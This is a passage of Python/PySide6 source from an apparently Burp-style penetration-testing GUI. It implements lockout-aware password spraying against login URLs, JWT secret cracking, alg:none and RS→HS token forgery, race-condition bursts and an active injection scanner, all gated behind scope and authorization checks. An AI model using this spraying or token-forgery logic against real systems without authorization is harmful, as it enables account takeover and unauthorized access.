            parts.append("<p style='color:#8d8d8d'>No NVD record found for that id (KEV/EPSS unavailable); showing "
                         "any public PoCs below.</p>")
        pinned = result["pinned"]
        if pinned:
            parts.append(f"<p><b>Pinned public exploits</b> ({len(pinned)}):</p><ul>")
            for e in pinned:
                extra = f" ★{e['stars']}" if e.get("stars") else ""
                src = escape(e.get("source", ""))
                parts.append(f"<li><a href='{escape(e['url'])}'>{escape(e['name'])}</a> "
                             f"<span style='color:#8d8d8d'>[{src}{extra}]</span></li>")
            parts.append("</ul>")
            parts.append("<p style='color:#ff832b'>These are third-party exploits — read the code before running it, "
                         "and only against targets you are authorized to test.</p>")
        else:
            parts.append("<p style='color:#8d8d8d'>No pinned public exploit found in the sources checked. "
                         "It may exist privately, or only as a technical write-up.</p>")
        self.cx_out.setHtml("".join(parts))

    # ---------------------------------------------------------------- Lockout-aware password spraying
    def _spray(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel(
            "<b>Lockout-aware password spray.</b> Tries one password across all accounts per round (not one account "
            "repeatedly), scheduled to stay under the target's lockout policy, and <b>halts the instant a lockout "
            "signature appears</b>. Active credential testing — <b>authorized, in-scope logins only</b>.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        self.sp_scope = QLabel("")
        self.sp_scope.setObjectName("Muted")
        self.sp_scope.setWordWrap(True)
        v.addWidget(self.sp_scope)

        urow = QHBoxLayout()
        urow.addWidget(QLabel("Login URL"))
        self.sp_url = mono(QLineEdit())
        self.sp_url.setPlaceholderText("https://app.target/login")
        self.sp_url.textChanged.connect(self._spray_sync)
        urow.addWidget(self.sp_url, 1)
        self.sp_ctype = QComboBox()
        self.sp_ctype.addItems(["form", "json"])
        urow.addWidget(self.sp_ctype)
        v.addLayout(urow)

        frow = QHBoxLayout()
        frow.addWidget(QLabel("User field"))
        self.sp_ufield = mono(QLineEdit())
        self.sp_ufield.setText("username")
        self.sp_ufield.setFixedWidth(130)
        frow.addWidget(self.sp_ufield)
        frow.addWidget(QLabel("Password field"))
        self.sp_pfield = mono(QLineEdit())
        self.sp_pfield.setText("password")
        self.sp_pfield.setFixedWidth(130)
        frow.addWidget(self.sp_pfield)
        frow.addStretch(1)
        v.addLayout(frow)

        self.sp_extra = mono(QLineEdit())
        self.sp_extra.setPlaceholderText("extra body fields (optional): csrf=TOKEN&remember=1")
        v.addWidget(self.sp_extra)

        lists = QHBoxLayout()
        ucol = QVBoxLayout()
        ucol.addWidget(QLabel("Usernames (one per line)"))
        self.sp_users = mono(QPlainTextEdit())
        self.sp_users.setPlaceholderText("alice\nbob\ncarol")
        ucol.addWidget(self.sp_users)
        lists.addLayout(ucol)
        pcol = QVBoxLayout()
        pcol.addWidget(QLabel("Passwords (one per line — keep it short)"))
        self.sp_pws = mono(QPlainTextEdit())
        self.sp_pws.setPlaceholderText("Winter2026!\nCompany123")
        pcol.addWidget(self.sp_pws)
        lists.addLayout(pcol)
        v.addLayout(lists)

        prow = QHBoxLayout()
        prow.addWidget(QLabel("Lockout after"))
        self.sp_maxatt = QSpinBox()
        self.sp_maxatt.setRange(0, 50)
        self.sp_maxatt.setValue(5)
        self.sp_maxatt.setToolTip("Failures that lock an account (0 = no known policy)")
        prow.addWidget(self.sp_maxatt)
        prow.addWidget(QLabel("attempts, within"))
        self.sp_window = QSpinBox()
        self.sp_window.setRange(0, 86400)
        self.sp_window.setValue(900)
        self.sp_window.setSuffix(" s")
        prow.addWidget(self.sp_window)
        prow.addWidget(QLabel("· delay/req"))
        self.sp_delay = QSpinBox()
        self.sp_delay.setRange(0, 60)
        self.sp_delay.setValue(1)
        self.sp_delay.setSuffix(" s")
        prow.addWidget(self.sp_delay)
        prow.addStretch(1)
        v.addLayout(prow)

        self.sp_ok = QCheckBox("I am authorized to test these accounts in the current engagement")
        self.sp_ok.toggled.connect(self._spray_sync)
        v.addWidget(self.sp_ok)

        brow = QHBoxLayout()
        self.sp_preview = QPushButton("Preview plan")
        self.sp_preview.clicked.connect(self._spray_preview_click)
        brow.addWidget(self.sp_preview)
        self.sp_start = QPushButton("Start spray")
        self.sp_start.setObjectName("Primary")
        self.sp_start.clicked.connect(self._spray_run)
        brow.addWidget(self.sp_start)
        self.sp_stop = QPushButton("Stop")
        self.sp_stop.clicked.connect(lambda: setattr(self, "_spray_cancel", True))
        self.sp_stop.setEnabled(False)
        brow.addWidget(self.sp_stop)
        brow.addStretch(1)
        v.addLayout(brow)

        self.sp_out = QTextBrowser()
        v.addWidget(self.sp_out, 1)
        self._spray_sync()
        return w

    def _spray_host(self) -> str:
        return urlparse(self.sp_url.text().strip()).hostname or ""

    def _spray_sync(self):
        host = self._spray_host()
        allowed, reason = exploit.authorize(getattr(self.win, "engagement", None), host)
        self.sp_scope.setText(f"✓ “{host}” is in scope." if allowed else "⛔ " + (reason or "Set an engagement scope."))
        self.sp_start.setEnabled(bool(allowed and self.sp_ok.isChecked()))

    def _spray_inputs(self):
        users = [u.strip() for u in self.sp_users.toPlainText().splitlines() if u.strip()]
        pws = [p for p in self.sp_pws.toPlainText().splitlines() if p]
        return users, pws

    def _spray_plan(self):
        users, pws = self._spray_inputs()
        return spray.plan(len(users), len(pws), self.sp_maxatt.value(), self.sp_window.value())

    def _spray_preview_click(self):
        users, pws = self._spray_inputs()
        if not users or not pws:
            self.win.toast("Add at least one username and one password.", 3000)
            return
        p = self._spray_plan()
        safe = ("<span style='color:#24a148'>lockout-safe</span>" if p["safe"]
                else "<span style='color:#da1e28'>⚠ policy too tight for a safe margin</span>")
        mins = round(p["est_duration_s"] / 60, 1)
        self.sp_out.setHtml(
            f"<p><b>Plan</b> — {safe}</p>"
            f"<ul><li>{len(users)} users × {len(pws)} passwords = <b>{p['total_attempts']}</b> attempts</li>"
            f"<li>{p['allowed_per_window']} password-round(s) per lockout window, in {p['batches']} batch(es)</li>"
            f"<li>{p['pauses']} pause(s) of {p['pause_s']}s ⇒ ~<b>{mins} min</b> of waiting</li></ul>"
            "<p style='color:#8d8d8d'>Each account gets at most one try per round, kept under the lockout "
            "threshold. The run stops immediately if any response looks like a lockout.</p>")

    def _spray_run(self):
        host = self._spray_host()
        allowed, reason = exploit.authorize(getattr(self.win, "engagement", None), host)
        if not (allowed and self.sp_ok.isChecked()):
            QMessageBox.warning(self, "Not authorized", reason or "Tick the authorization box first.")
            return
        users, pws = self._spray_inputs()
        if not users or not pws:
            self.win.toast("Add at least one username and one password.", 3000)
            return
        url = self.sp_url.text().strip()
        ufield, pfield = self.sp_ufield.text().strip() or "username", self.sp_pfield.text().strip() or "password"
        ctype = self.sp_ctype.currentText()
        extra = self.sp_extra.text().strip()
        maxatt, window, delay = self.sp_maxatt.value(), self.sp_window.value(), self.sp_delay.value()
        plan = self._spray_plan()
        px, vf = self.win.proxies(), self.win.verify_tls()
        self._spray_cancel = False
        self.sp_start.setEnabled(False)
        self.sp_stop.setEnabled(True)
        self.sp_out.setHtml("<p style='color:#8d8d8d'>Establishing a failure baseline, then spraying "
                            "(lockout-safe)…</p>")

        def extra_pairs():
            from urllib.parse import parse_qsl
            return parse_qsl(extra, keep_blank_values=True) if extra else []

        def send(user, pw):
            import json as _json

            import requests
            if ctype == "json":
                d = {ufield: user, pfield: pw}
                d.update(dict(extra_pairs()))
                data, headers = _json.dumps(d), {"Content-Type": "application/json"}
            else:
                from urllib.parse import urlencode
                data = urlencode([(ufield, user), (pfield, pw)] + extra_pairs())
                headers = {"Content-Type": "application/x-www-form-urlencoded"}
            r = requests.post(url, data=data, headers=headers, timeout=15, proxies=px, verify=vf,
                              allow_redirects=False)
            return {"status": r.status_code, "body": r.text[:20000], "length": len(r.content),
                    "location": r.headers.get("Location", "")}

        def nap(seconds):
            import time as _t
            waited = 0.0
            while waited < seconds and not self._spray_cancel:
                _t.sleep(min(0.5, seconds - waited))
                waited += 0.5

        def work():
            import secrets as _s
            baseline = send(users[0], "wyrm_wrong_" + _s.token_hex(4))   # a deliberate failure to compare against
            hits, events = [], []
            total_rounds = len(pws)
            for ridx, pw in enumerate(pws, start=1):
                for user in users:
                    if self._spray_cancel:
                        return {"hits": hits, "events": events, "stopped": True, "baseline": baseline}
                    resp = send(user, pw)
                    verdict = spray.classify(resp, baseline)
                    if verdict == "success":
                        hits.append({"user": user, "password": pw})
                    elif verdict == "lockout":
                        events.append(f"Lockout detected on {user} — stopping.")
                        return {"hits": hits, "events": events, "lockout": True, "baseline": baseline}
                    if delay:
                        nap(delay)
                if spray.pause_after_round(ridx, plan["allowed_per_window"], total_rounds) and maxatt > 0:
                    events.append(f"Pausing {window}s to stay under the lockout window…")
                    nap(window)
            return {"hits": hits, "events": events, "baseline": baseline}

        self.win.runner.run(work, self._spray_show)

    def _spray_show(self, ok, result):
        self.sp_start.setEnabled(True)
        self.sp_stop.setEnabled(False)
        self._spray_sync()
        if not ok:
            self.sp_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Spray failed: "
                                f"{escape(str(result))}</pre>")
            return
        hits = result.get("hits", [])
        parts = []
        if hits:
            parts.append(f"<p style='color:#da1e28'><b>⚠ {len(hits)} valid credential(s) found</b></p><ul>")
            for h in hits:
                parts.append(f"<li style='color:#da1e28'><code>{escape(h['user'])} : {escape(h['password'])}</code></li>")
            parts.append("</ul>")
        else:
            parts.append("<p style='color:#24a148'>No valid credentials from this password set.</p>")
        if result.get("lockout"):
            parts.append("<p style='color:#ff832b'>Stopped: a lockout signature appeared. Wait for the window to "
                         "reset and spray fewer passwords, or confirm the policy.</p>")
        if result.get("stopped"):
            parts.append("<p style='color:#8d8d8d'>Stopped by you.</p>")
        for e in result.get("events", []):
            parts.append(f"<p style='color:#8d8d8d'>{escape(e)}</p>")
        parts.append("<p style='color:#8d8d8d'>Verify any hit manually before relying on it; classification is "
                     "heuristic (compared against a known-failure baseline).</p>")
        self.sp_out.setHtml("".join(parts))

    def _decoder(self):
        w = QWidget()
        v = QVBoxLayout(w)
        self.d_in = mono(QPlainTextEdit())
        self.d_in.setPlaceholderText("Paste text to encode / decode")
        v.addWidget(self.d_in, 1)
        row = QHBoxLayout()
        self.d_op = QComboBox()
        self.d_op.addItems(list(tools.TRANSFORMS))
        row.addWidget(self.d_op, 1)
        d_tips = {"Apply": "Run the selected transform on the input",
                  "Smart decode": "Auto-detect and peel back layers of encoding (base64, URL, hex…)",
                  "↑ Use output": "Move the output back up into the input to chain another transform"}
        for label, fn in (("Apply", self._apply), ("Smart decode", self._smart), ("↑ Use output", self._swap)):
            b = QPushButton(label)
            b.setToolTip(d_tips[label])
            b.clicked.connect(fn)
            row.addWidget(b)
        v.addLayout(row)
        self.d_out = mono(QPlainTextEdit())
        self.d_out.setReadOnly(True)
        v.addWidget(self.d_out, 1)
        return w

    def _apply(self):
        self.d_out.setPlainText(tools.transform(self.d_op.currentText(), self.d_in.toPlainText()))

    def _smart(self):
        steps = tools.smart_decode(self.d_in.toPlainText())
        self.d_out.setPlainText("\n\n".join(f"── {name} ──\n{val}" for name, val in steps) or "Nothing to decode.")

    def _swap(self):
        out = self.d_out.toPlainText()
        if "── " in out:
            out = out.rsplit("──\n", 1)[-1]
        self.d_in.setPlainText(out)

    def _jwt(self):
        w = QWidget()
        v = QVBoxLayout(w)
        self.j_in = mono(QPlainTextEdit())
        self.j_in.setPlaceholderText("Paste a JWT (eyJ…)")
        self.j_in.setMaximumHeight(110)
        self.j_in.textChanged.connect(self._decode_jwt)
        v.addWidget(self.j_in)
        self.j_out = mono(QPlainTextEdit())
        self.j_out.setReadOnly(True)
        v.addWidget(self.j_out, 1)
        words = QHBoxLayout()
        words.addWidget(QLabel("Extra secrets"))
        self.j_words = mono(QLineEdit())
        self.j_words.setPlaceholderText("optional wordlist — comma or space separated")
        words.addWidget(self.j_words, 1)
        v.addLayout(words)
        self.j_pub = mono(QPlainTextEdit())
        self.j_pub.setPlaceholderText("RSA/EC public key (PEM) — for alg-confusion (RS→HS); paste the server's "
                                      "published key (JWKS / .well-known / cert)")
        self.j_pub.setMaximumHeight(72)
        v.addWidget(self.j_pub)
        brow = QHBoxLayout()
        self.j_crack = QPushButton("Crack HS secret")
        self.j_crack.setToolTip("Try to recover the HMAC signing secret from a wordlist (offline)")
        self.j_crack.clicked.connect(self._jwt_crack)
        self.j_none = QPushButton("Forge alg:none")
        self.j_none.setToolTip("Re-issue this token with alg:none (no signature) to test if the server accepts it")
        self.j_none.clicked.connect(self._jwt_forge_none)
        self.j_confusion = QPushButton("Forge RS→HS (alg-confusion)")
        self.j_confusion.setToolTip("Re-sign the token as HS256 using the server's public key — tests the RS→HS algorithm-confusion flaw")
        self.j_confusion.clicked.connect(self._jwt_forge_confusion)
        brow.addWidget(self.j_crack)
        brow.addWidget(self.j_none)
        brow.addWidget(self.j_confusion)
        brow.addStretch(1)
        v.addLayout(brow)
        return w

    def _jwt_crack(self):
        from ..security import authcrack
        t = self.j_in.toPlainText().strip()
        if not t:
            return
        extra = [s for s in re.split(r"[,\s]+", self.j_words.text().strip()) if s]
        secrets = list(dict.fromkeys(list(authcrack.DEFAULT_SECRETS) + extra))
        self.j_crack.setEnabled(False)
        self.j_crack.setText("Cracking…")

        def done(ok, res):
            self.j_crack.setEnabled(True)
            self.j_crack.setText("Crack HS secret")
            if ok and res:
                self.j_out.setPlainText(f"✓ SECRET CRACKED: {res!r}\n\nThis token is signed with a guessable "
                                        "HMAC secret — you can forge any claims. Rotate to a long random secret.\n\n"
                                        + self.j_out.toPlainText())
            elif ok:
                self.j_out.setPlainText("No secret found in the wordlist (tried "
                                        f"{len(secrets)}). Add more candidates in Extra secrets.\n\n"
                                        + self.j_out.toPlainText())
            else:
                QMessageBox.warning(self, "Crack failed", str(res))
        self.win.runner.run(lambda: authcrack.crack_hs(t, secrets), done)

    def _jwt_forge_none(self):
        from ..security import authcrack
        t = self.j_in.toPlainText().strip()
        if not t:
            return
        try:
            forged = authcrack.forge_alg_none(t)
        except Exception as e:  # noqa: BLE001
            QMessageBox.warning(self, "Can't forge", str(e))
            return
        QGuiApplication.clipboard().setText(forged)
        self.j_out.setPlainText(f"FORGED alg:none TOKEN (copied to clipboard):\n\n{forged}\n\n"
                                "Send it from Repeater to test whether the server accepts an unsigned token "
                                "(a server that does is critically broken).\n\n" + self.j_out.toPlainText())

    def _jwt_forge_confusion(self):
        from ..security import authcrack
        t = self.j_in.toPlainText().strip()
        if not t:
            return
        pub = self.j_pub.toPlainText().strip()
        if not pub:
            QMessageBox.information(self, "Public key needed",
                                    "Paste the server's RSA/EC public key (PEM) — the one it publishes (JWKS, a "
                                    "/.well-known document, or a TLS/signing certificate). Alg-confusion re-signs "
                                    "the token as HS256 using that public key as the HMAC secret.")
            return
        try:
            variants = authcrack.alg_confusion_variants(t, None, pub)   # keep the original claims for a clean proof
        except Exception as e:  # noqa: BLE001
            QMessageBox.warning(self, "Can't forge", str(e))
            return
        QGuiApplication.clipboard().setText(variants[0][1])
        blocks = "\n".join(f"— {lbl}:\n{tok}\n" for lbl, tok in variants)
        self.j_out.setPlainText(
            "FORGED RS→HS ALG-CONFUSION TOKENS (first variant copied to clipboard):\n\n" + blocks +
            "\nServers differ on the exact key bytes they HMAC-verify with, so try each variant from Repeater. "
            "If one is accepted, the server trusts the token's own alg header and verifies an attacker-signed "
            "HS256 token with its own public key — full token forgery from public material. Fix: pin the expected "
            "algorithm server-side.\n\n" + self.j_out.toPlainText())

    def _decode_jwt(self):
        t = self.j_in.toPlainText().strip()
        if not t:
            self.j_out.clear()
            return
        try:
            d = tools.decode_jwt(t)
            notes = list(d["notes"])
            weak = tools.jwt_weak_secret(t)   # offline HS* common-secret check
            if weak is not None:
                notes.insert(0, f"⚠ WEAK SIGNING SECRET: this token is signed with {weak!r} — forge/tamper at will. "
                                "Rotate to a long random secret.")
            self.j_out.setPlainText("NOTES\n" + "\n".join(f"• {n}" for n in notes) +
                                    "\n\nHEADER\n" + json.dumps(d["header"], indent=2) +
                                    "\n\nPAYLOAD\n" + json.dumps(d["payload"], indent=2) +
                                    f"\n\nSignature present: {d['signature_present']} (not verified)")
        except Exception as e:  # noqa: BLE001
            self.j_out.setPlainText(f"Can't decode: {e}")

    def _hash(self):
        w = QWidget()
        v = QVBoxLayout(w)
        self.h_in = mono(QLineEdit())
        self.h_in.setPlaceholderText("Paste a hash to identify, or text to hash")
        self.h_in.textChanged.connect(self._hash_update)
        v.addWidget(self.h_in)
        krow = QHBoxLayout()
        krow.addWidget(QLabel("HMAC key"))
        self.h_key = mono(QLineEdit())
        self.h_key.setPlaceholderText("optional — adds HMAC-* rows")
        self.h_key.textChanged.connect(self._hash_update)
        krow.addWidget(self.h_key, 1)
        v.addLayout(krow)
        self.h_out = mono(QPlainTextEdit())
        self.h_out.setReadOnly(True)
        v.addWidget(self.h_out, 1)
        return w

    def _hash_update(self):
        s = self.h_in.text()
        if not s:
            self.h_out.clear()
            return
        lines = ["IDENTIFY (if this is a hash)", "  " + " / ".join(tools.identify_hash(s))]
        from ..security import payloads as _pl
        hit = tools.crack_hint(s, _pl.LISTS.get("Common passwords", []) + _pl.LISTS.get("Common usernames", []))
        if hit:
            lines.append(f"  ⚠ WEAK: matches {hit[0]!r} ({hit[1].upper()}) — a known common password")
        lines += ["", "HASH OF THIS TEXT"]
        lines += [f"  {k:10} {v}" for k, v in tools.compute_hashes(s).items()]
        hm = tools.hmac_hashes(s, self.h_key.text())
        if hm:
            lines += ["", f"HMAC (key {self.h_key.text()!r})"]
            lines += [f"  {k:12} {v}" for k, v in hm.items()]
        self.h_out.setPlainText("\n".join(lines))

    def _repeater(self):
        w = QWidget()
        v = QVBoxLayout(w)
        # --- session tabs: each request is its own tab, like Burp/Caido Repeater, so opening a new
        #     one (or sending from Traffic) never overwrites an existing test. State is kept per tab.
        self.r_sessions: list[dict] = []
        self.r_current = -1
        self._r_switching = False
        tabrow = QHBoxLayout()
        tabrow.setSpacing(2)
        self.r_tabs = QTabBar()
        self.r_tabs.setTabsClosable(True)
        self.r_tabs.setExpanding(False)
        self.r_tabs.setElideMode(Qt.TextElideMode.ElideRight)
        self.r_tabs.setUsesScrollButtons(True)
        self.r_tabs.currentChanged.connect(self._r_tab_changed)
        self.r_tabs.tabCloseRequested.connect(self._r_close_tab)
        tabrow.addWidget(self.r_tabs, 1)
        r_add = QToolButton()
        r_add.setText("+")
        r_add.setToolTip("New Repeater tab")
        r_add.setFixedSize(26, 24)
        r_add.clicked.connect(lambda: self._r_new_session())
        tabrow.addWidget(r_add, 0)
        v.addLayout(tabrow)
        # Burp/Caido-style: the method + URL live on the FIRST line of the request editor (no separate combo/field),
        # so the whole HTTP request reads as one raw message. This row is just the actions.
        row = QHBoxLayout()
        row.setSpacing(8)
        self.r_send = QPushButton("Send")
        self.r_send.setObjectName("Primary")
        self.r_send.setToolTip("Send this request and show the response below  (Ctrl+Enter)")
        self.r_send.clicked.connect(self._send)
        row.addWidget(self.r_send)
        r_paste = QPushButton("Paste raw")
        r_paste.setToolTip("Fill this request from a raw HTTP request OR a curl command on the clipboard "
                           "(e.g. copied from Proxy/Burp, or the Network tab's 'Copy as cURL')")
        r_paste.clicked.connect(self._r_paste_raw)
        row.addWidget(r_paste)
        r_import = QPushButton("Import API")
        r_import.setToolTip("Import an OpenAPI/Swagger, Postman or GraphQL description and load a request into "
                            "the Repeater")
        r_import.clicked.connect(self._r_import_api)
        row.addWidget(r_import)
        row.addStretch(1)
        v.addLayout(row)

        pane = _pane  # shared helper: same spacing everywhere

        split = QSplitter(Qt.Orientation.Vertical)
        self.r_req = mono(QPlainTextEdit())   # line 1 = "METHOD url"; the rest = request headers (Burp-style)
        self.r_req.setPlaceholderText("GET https://target/api/…\nHeader: value (one per line)")
        self._req_hl = RawRequestHighlighter(self.r_req)   # colour the method/URL line and header names
        self.r_body = mono(QPlainTextEdit())
        self.r_body.setPlaceholderText("Request body")
        self._body_hl = BodyHighlighter(self.r_body)       # colour JSON / XML / form payloads
        for _ed in (self.r_req, self.r_body):              # Ctrl+Enter sends from the editor (Burp/Caido muscle memory)
            _sc = QShortcut(QKeySequence("Ctrl+Return"), _ed)
            _sc.setContext(Qt.ShortcutContext.WidgetWithChildrenShortcut)
            _sc.activated.connect(self._send)
        # Soft-wrap long lines so a minified payload / long URL flows onto the next line (Burp-style) instead of
        # scrolling off to the right. Wrap at a word boundary where possible, else anywhere.
        for _ed in (self.r_req, self.r_body):
            _ed.setLineWrapMode(QPlainTextEdit.LineWrapMode.WidgetWidth)
            _ed.setWordWrapMode(QTextOption.WrapMode.WrapAtWordBoundaryOrAnywhere)
        # response area with a Raw / Preview toggle (Preview renders HTML with JavaScript OFF — safe)
        from PySide6.QtWebEngineWidgets import QWebEngineView
        from PySide6.QtWebEngineCore import QWebEngineSettings
        self.r_resp = mono(QTextBrowser())
        self.r_resp.setOpenLinks(False)
        self.r_preview = None  # web view created on first Preview click (keeps startup fast)
        self.r_resp_stack = QStackedWidget()
        self.r_resp_stack.addWidget(self.r_resp)
        self.r_busy = SkeletonOverlay(self.r_resp_stack)
        # Preview: spinner while the HTML (and its images/CSS) renders; a timer stops it if a resource hangs
        self._preview_timeout = QTimer(self, singleShot=True, interval=15000)
        self._preview_timeout.timeout.connect(self._preview_done)
        self.r_seg = {}

        def resp_toggle(head):
            tips = {"raw": "Show the raw response text (headers and body)",
                    "preview": "Render the response body as a page (JavaScript off — safe)"}
            for key, label in (("raw", "Raw"), ("preview", "Preview")):
                b = QPushButton(label)
                b.setObjectName("Segment")
                b.setCheckable(True)
                b.setFixedHeight(24)
                b.setMaximumWidth(80)
                b.setToolTip(tips[key])
                b.clicked.connect(lambda _c, k=key: self._resp_view(k))
                head.addWidget(b)
                self.r_seg[key] = b
            self.r_seg["raw"].setChecked(True)

        def body_tools(head):
            b = QPushButton("Beautify JSON")
            b.setObjectName("Segment")
            b.setFixedHeight(24)
            b.setMaximumWidth(110)
            b.setToolTip("Pretty-print the request body if it's JSON")
            b.clicked.connect(self._r_beautify_body)
            head.addWidget(b)

        split.addWidget(pane("Request", self.r_req))
        split.addWidget(pane("Request body", self.r_body, body_tools))
        split.addWidget(pane("Response", self.r_resp_stack, resp_toggle))
        split.setSizes([140, 80, 320])
        v.addWidget(split, 1)
        row2 = QHBoxLayout()
        row2.setSpacing(10)
        self.r_follow = QCheckBox("Follow redirects")
        row2.addWidget(self.r_follow)
        row2.addStretch(1)
        # Group the three request actions in one container so they stay TOGETHER and wrap as a single unit when the
        # panel is narrow (the panel auto-wraps wide rows via make_rows_wrap; its own QHBoxLayout isn't re-wrapped
        # because its parent is this QWidget, not a box layout — so the three never split across lines).
        actions = QWidget()
        arow = QHBoxLayout(actions)
        arow.setContentsMargins(0, 0, 0, 0)
        arow.setSpacing(10)
        # Plain buttons in the app's normal colour — same as every other action button, at the standard height.
        scan = QPushButton("Active scan")
        scan.setToolTip("Audit this request for XSS / SQLi / SSTI / traversal / open redirect / CRLF (in-scope only)")
        scan.clicked.connect(lambda: self._r_active_scan())
        arow.addWidget(scan)
        self.r_race = QPushButton("Race ×20")
        self.r_race.setToolTip("Fire 20 copies of this request at once to test for a race condition (TOCTOU) — "
                               "e.g. redeeming a single-use coupon twice. In-scope targets only.")
        self.r_race.clicked.connect(self._r_race)
        arow.addWidget(self.r_race)
        # A themed QPushButton (not a bare QToolButton) so it matches the other buttons and gets a clean chevron
        # drop-down arrow (QPushButton::menu-indicator in the theme) instead of the platform's default triangle.
        copy = QPushButton("Copy as")
        copy.setToolTip("Copy this request as code for another tool (cURL, Python, fetch, PowerShell)")
        cmenu = QMenu(copy)
        for lang in reqexport.LANGS:
            cmenu.addAction(lang, lambda l=lang: self._r_copy_as(l))
        copy.setMenu(cmenu)
        # The themed chevron is drawn in the text colour (dark on a light theme), which disappears on this dark
        # button. Give Copy as its own WHITE chevron so the drop-down arrow is clearly visible.
        try:
            from pathlib import Path
            ui_dir = Path(self.win.data_dir) / "ui"
            ui_dir.mkdir(parents=True, exist_ok=True)
            wchev = ui_dir / "chevron-white.svg"
            if not wchev.exists():
                wchev.write_text("<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 16 16'>"
                                 "<path d='M3 6l5 5 5-5' fill='none' stroke='#ffffff' stroke-width='1.4'/></svg>",
                                 encoding="utf-8")
            copy.setStyleSheet(
                f"QPushButton::menu-indicator{{image:url('{wchev.as_posix()}');subcontrol-origin:padding;"
                "subcontrol-position:right center;width:11px;height:11px;left:-8px;}")
        except Exception:   # noqa: BLE001 - if the asset can't be written, fall back to the themed chevron
            pass
        arow.addWidget(copy)
        row2.addWidget(actions)
        v.addLayout(row2)
        # relabel the active tab as the request line changes, so tabs stay recognizable
        self.r_req.textChanged.connect(self._r_relabel)
        self._r_new_session()  # start with one empty session
        return w

    # ---------------------------------------------------------------- raw request parse / compose
    def _r_live(self):
        """Parse the raw request editor (line 1 = 'METHOD url', rest = headers) and the body pane.
        Returns (method, url, headers_text, body)."""
        self._ensure_tool("Repeater")   # may be called (e.g. from AI Triage) before Repeater was ever shown
        method, url, headers = split_request(self.r_req.toPlainText())
        return method, url, headers, self.r_body.toPlainText()

    @staticmethod
    def _r_compose(method, url, headers):
        return compose_request(method, url, headers)

    def _r_active_scan(self):
        method, url, headers, body = self._r_live()
        self.win.security.audit.scan_request(method, url, tools.parse_headers(headers), body)

    # ---------------------------------------------------------------- Repeater sessions
    def _r_label(self, method, url):
        host = urlparse(url).hostname or ""
        tail = ((host + (urlparse(url).path or "")).rstrip("/"))[:24]
        return (f"{method} {tail}".strip() if tail else f"{method} (empty)")

    def _r_blank(self):
        return {"method": "GET", "url": "", "headers": "", "body": "", "follow": False,
                "resp_html": "", "last_body": ""}

    def _r_capture(self):
        """Write the live editors into the current session dict."""
        if 0 <= self.r_current < len(self.r_sessions):
            s = self.r_sessions[self.r_current]
            s["method"], s["url"], s["headers"], s["body"] = self._r_live()
            s["follow"] = self.r_follow.isChecked()
            s["resp_html"] = self.r_resp.toHtml()
            s["last_body"] = getattr(self, "_last_body", "")

    def _r_restore(self, i):
        """Load session i into the live editors."""
        s = self.r_sessions[i]
        self.r_req.setPlainText(self._r_compose(s["method"], s["url"], s["headers"]))
        self.r_body.setPlainText(s["body"])
        self.r_follow.setChecked(s["follow"])
        self._last_body = s["last_body"]
        if s["resp_html"]:
            self.r_resp.setHtml(s["resp_html"])
        else:
            self.r_resp.clear()
        self._resp_view("raw")

    def _r_tab_changed(self, i):
        if self._r_switching or i < 0 or i >= len(self.r_sessions):
            return
        self.r_current = i
        self._r_switching = True   # suppress relabel churn while we repopulate the editors
        self._r_restore(i)
        self._r_switching = False

    def _r_new_session(self, method="GET", url="", headers="", body=""):
        self._r_capture()
        self.r_sessions.append({**self._r_blank(), "method": method or "GET",
                                "url": url, "headers": headers, "body": body})
        self._r_switching = True
        idx = self.r_tabs.addTab(self._r_label(method or "GET", url))
        self.r_tabs.setCurrentIndex(idx)
        self.r_current = idx
        self._r_restore(idx)
        self._r_switching = False

    def _r_close_tab(self, i):
        if i < 0 or i >= len(self.r_sessions):
            return
        if len(self.r_sessions) == 1:  # keep one tab alive — just reset it
            self.r_sessions[0] = self._r_blank()
            self._last_body = ""
            self._r_restore(0)
            self.r_tabs.setTabText(0, self._r_label("GET", ""))
            return
        del self.r_sessions[i]
        self._r_switching = True
        self.r_tabs.removeTab(i)
        self._r_switching = False
        self.r_current = self.r_tabs.currentIndex()
        if 0 <= self.r_current < len(self.r_sessions):
            self._r_restore(self.r_current)

    def _r_relabel(self):
        if self._r_switching:
            return
        if 0 <= self.r_current < self.r_tabs.count():
            method, url, _h, _b = self._r_live()
            self.r_tabs.setTabText(self.r_current, self._r_label(method, url))

    # ---------------------------------------------------------------- Match & Replace
    def _rewrite(self):
        from ..security.rewrite import Rule
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel("Rewrite request headers for hosts <b>in the active engagement's scope</b> (like Burp/Caido "
                      "Match &amp; Replace). Useful for a custom User-Agent, an auth header, or X-Forwarded-For tests.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)
        self.rw_table = QTreeWidget()
        self.rw_table.setHeaderLabels(["On", "Name", "Host", "Header", "Match (regex)", "Value", ""])
        self.rw_table.setRootIsDecorated(False)
        for i, wdt in enumerate((40, 110, 130, 130, 130, 140, 70)):
            self.rw_table.setColumnWidth(i, wdt)
        v.addWidget(self.rw_table, 1)
        row = QHBoxLayout()
        rw_tips = {"Add rule": "Add a new header-rewrite rule (edit its cells inline)",
                   "Remove": "Delete the selected rule",
                   "Import…": "Load rules from a JSON file (appended to your list)",
                   "Export…": "Save your rules to a JSON file"}
        for label, fn in (("Add rule", self._rw_add), ("Remove", self._rw_remove),
                          ("Import…", self._rw_import), ("Export…", self._rw_export)):
            b = QPushButton(label)
            b.setToolTip(rw_tips[label])
            b.clicked.connect(fn)
            row.addWidget(b)
        row.addStretch(1)
        self.rw_status = QLabel("")
        self.rw_status.setObjectName("Muted")
        row.addWidget(self.rw_status)
        v.addLayout(row)
        self._rw_refresh()
        return w

    def _rw_refresh(self):
        self.rw_table.clear()
        if not hasattr(self.win, "rules"):
            return
        for idx, r in enumerate(self.win.rules.rules):
            it = QTreeWidgetItem(["", r.name, r.host_glob, r.header, r.match, r.replace])
            it.setData(0, Qt.ItemDataRole.UserRole, idx)
            it.setCheckState(0, Qt.CheckState.Checked if r.enabled else Qt.CheckState.Unchecked)
            it.setFlags(it.flags() | Qt.ItemFlag.ItemIsEditable | Qt.ItemFlag.ItemIsUserCheckable)
            self.rw_table.addTopLevelItem(it)
        eng = self.win.engagement
        self.rw_status.setText(f"Scope: {eng.name}" if eng else "No engagement — rules apply to no hosts until you pick one")
        try:
            self.rw_table.itemChanged.disconnect()
        except RuntimeError:
            pass
